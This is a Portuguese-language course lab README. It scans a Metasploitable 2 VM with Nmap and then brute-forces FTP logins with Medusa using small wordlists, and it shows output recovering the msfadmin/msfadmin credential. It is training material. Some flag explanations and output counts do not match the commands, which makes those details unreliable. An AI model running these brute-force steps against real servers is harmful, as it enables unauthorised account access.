# README.md — Reconhecimento de serviços e auditoria de autenticação com Nmap e Medusa

> Escopo: este roteiro é destinado exclusivamente a um laboratório próprio e isolado, como Kali Linux contra uma VM Metasploitable 2. Não execute testes de força bruta em servidores de terceiros.

# Cybersecuritysantander
# Curso de Cyber Security Santander DIO


## 1. Objetivo

O objetivo inicial deste exercício é realizar o reconhecimento de uma
máquina e identificar quais portas e serviços de rede estão disponíveis.
O FTP não foi definido previamente como alvo: ele foi escolhido como
estudo de caso porque a varredura com Nmap identificou a porta TCP 21
aberta na máquina analisada.

Depois dessa descoberta, o roteiro demonstra como fazer uma auditoria
controlada da autenticação FTP, em laboratório autorizado, usando:

- Nmap: identificar portas e serviços e, neste caso, verificar a
  configuração FTP e auditar credenciais de teste.
- Medusa: realizar uma segunda auditoria de autenticação FTP usando
  listas locais de usuários e senhas.

O mesmo processo de reconhecimento pode revelar outros serviços. A
escolha de qual serviço será analisado deve ser baseada nos resultados
da varredura e no escopo autorizado do teste.

## 2. Reconhecimento inicial: localizar portas abertas

Antes de escolher um serviço para analisar, faça uma varredura da
máquina autorizada:

nmap -sV -n 192.168.56.102

Esse comando verifica as portas mais comuns e tenta identificar os
serviços e suas versões:

nmap: inicia a ferramenta de reconhecimento.
-sV: tenta identificar o serviço e a versão que está atendendo em cada porta encontrada.
-n: desativa a resolução DNS, evitando consultas de nomes.
192.168.56.102: IP de exemplo da máquina de laboratório.

Para verificar todas as portas TCP, em vez do conjunto padrão de portas
mais comuns, use:

nmap -sV -n -p- 192.168.56.102

O parâmetro -p solicita a verificação das portas TCP de 1 a 65535.
Essa varredura pode demorar mais.

Exemplo de resultado hipotético:

PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http

A saída real depende dos serviços ativos na máquina. Neste roteiro, o
FTP será explorado como estudo de caso porque a porta 21/tcp foi
encontrada aberta. Se outra porta ou serviço for identificado, a etapa
seguinte deverá ser adaptada ao serviço correspondente.

## 3. Topologia do laboratório

Exemplo utilizado neste documento:

  Máquina            Função                        Endereço de exemplo
  ------------------ ----------------------------- ---------------------
  Kali Linux         Máquina de auditoria          192.168.56.101
  Metasploitable 2   Servidor FTP de laboratório   192.168.56.102

Substitua os endereços pelos IPs reais das VMs. Confirme que ambas estão
em uma rede virtual isolada (por exemplo, Host-only) e que você tem
autorização para testar o alvo.


## 4. Criar as wordlists

Crie uma lista pequena de usuários para o exercício:

echo -e "user\nmsfadmin\nadmin\nroot\nguest\nftp\ntest" > users.txt

Crie uma lista pequena de senhas de laboratório:

echo -e "123456\npassword\nqwerty\nmsfadmin\nguest\ntest" > pass.txt

Os arquivos devem estar no diretório de onde os comandos serão
executados. O operador >.

## 5. Confirmar o serviços com portas abertas com Nmap

Faça primeiro uma verificação:


nmap -sV -n -p 21,22,80,445,139 192.168.56.102

Significado dos parâmetros:

-   -sV: tenta identificar o serviço e sua versão.
-   -n: desativa a resolução DNS.
-   -p : verifica portas.

Se a porta estiver acessível, o resultado normalmente mostrará
"porta"/tcp open. A versão exibida depende do servidor instalado.


## 6. Utilizando Ferramenta Medusa para força bruta

Execute comando com as listas locais:

medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 56 -F

Significado dos parâmetros:
- -h: endereço do servidor de laboratório.
- -U: arquivo com nomes de usuário.
- -P: arquivo com senhas.
- -M ftp: seleciona o módulo FTP.
- -t 1: limita a uma tarefa concorrente.
- -f: interrompe a execução quando uma credencial válida é
  encontrada.

 RESULTADO 
 
┌──(kali㉿kali)-[~]
└─$ medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2026-12-06 13:40:09 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: user (1 of 3, 1 complete) Password: 123456 (1 of 4 complete)
2026-12-06 13:40:09 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (2 of 3, 1 complete) Password: 123456 (1 of 4 complete)
2026-12-06 13:40:09 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: user (1 of 3, 1 complete) Password: msfadmin (2 of 4 complete)
2026-12-06 13:40:09 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (2 of 3, 2 complete) Password: password (2 of 4 complete)
2026-12-06 13:40:09 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: user (1 of 3, 2 complete) Password: qwerty (3 of 4 complete)
2026-12-06 13:40:09 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: user (1 of 3, 2 complete) Password: password (4 of 4 complete)
2026-12-06 13:40:09 ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1, 0 complete) User: msfadmin (2 of 3, 2 complete) Password: msfadmin (3 of 4 complete)
2026-12-06 13:40:09 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]

EVIDENCIA DE SUCESSO NO PROCEDIMENTO DE FORÇA BRUTA COM MEDUSA.

2026-12-06 13:40:09 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]

